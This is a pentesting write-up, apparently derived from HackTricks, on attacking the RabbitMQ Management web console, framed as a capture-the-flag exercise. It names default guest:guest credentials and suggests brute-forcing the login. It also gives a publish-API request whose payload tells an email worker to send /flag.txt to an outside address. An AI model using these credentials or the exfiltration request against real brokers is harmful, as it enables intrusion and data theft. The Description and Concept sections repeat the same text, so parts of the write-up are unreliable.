# 15672 - Pentesting RabbitMQ Management

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D313B8BF811F8F8A`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/15672-pentesting-rabbitmq-management.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/15672-pentesting-rabbitmq-management.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

You can learn more about RabbitMQ in 5671,5672 - Pentesting AMQP.\ In this port you may find the RabbitMQ Management web console if the management plugin is enabled.\ The main page should looks like this:

## Concept

You can learn more about RabbitMQ in 5671,5672 - Pentesting AMQP.\ In this port you may find the RabbitMQ Management web console if the management plugin is enabled.\ The main page should looks like this:

## Objective

Reproduce the documented solution for 15672 - Pentesting RabbitMQ Management and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration

## Tools

hashcat

## Phases

### enumeration: Enumeration

The default credentials are "_guest_":"_guest_". If they aren't working you may try to brute-force the login. To manually start this module you need to execute: Once you have correctly authenticated you will see the admin console: Also, if you have valid credentials you may find interesting the information of http://localhost:15672/api/connections Note also that it's possible to publish data inside a queue using the API of this service with a request like:

**Expected:** rabbitmq-plugins enable rabbitmq_management
service rabbitmq-server restart
...
POST /api/exchanges/%2F/amq.default/publish HTTP/1.1
Host: {target_ip}:15672
Authorization: Basic dGVzdDp0ZXN0
Accept: */*
Content-Type: application/json;charset=UTF-8
Content-Length: 267

{"vhost":"/","name":"amq.default","properties":{"delivery_mode":1,"headers":{}},"routing_key":"email","delivery_mode":"1","payload":"{\"to\":\"zevtnax+ppp@gmail.com\", \"attachments\": [{\"path\": \"/flag.txt\"}]}","headers":{},"props":{},"payload_encoding":"string"}

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/15672-pentesting-rabbitmq-management.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/15672-pentesting-rabbitmq-management.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
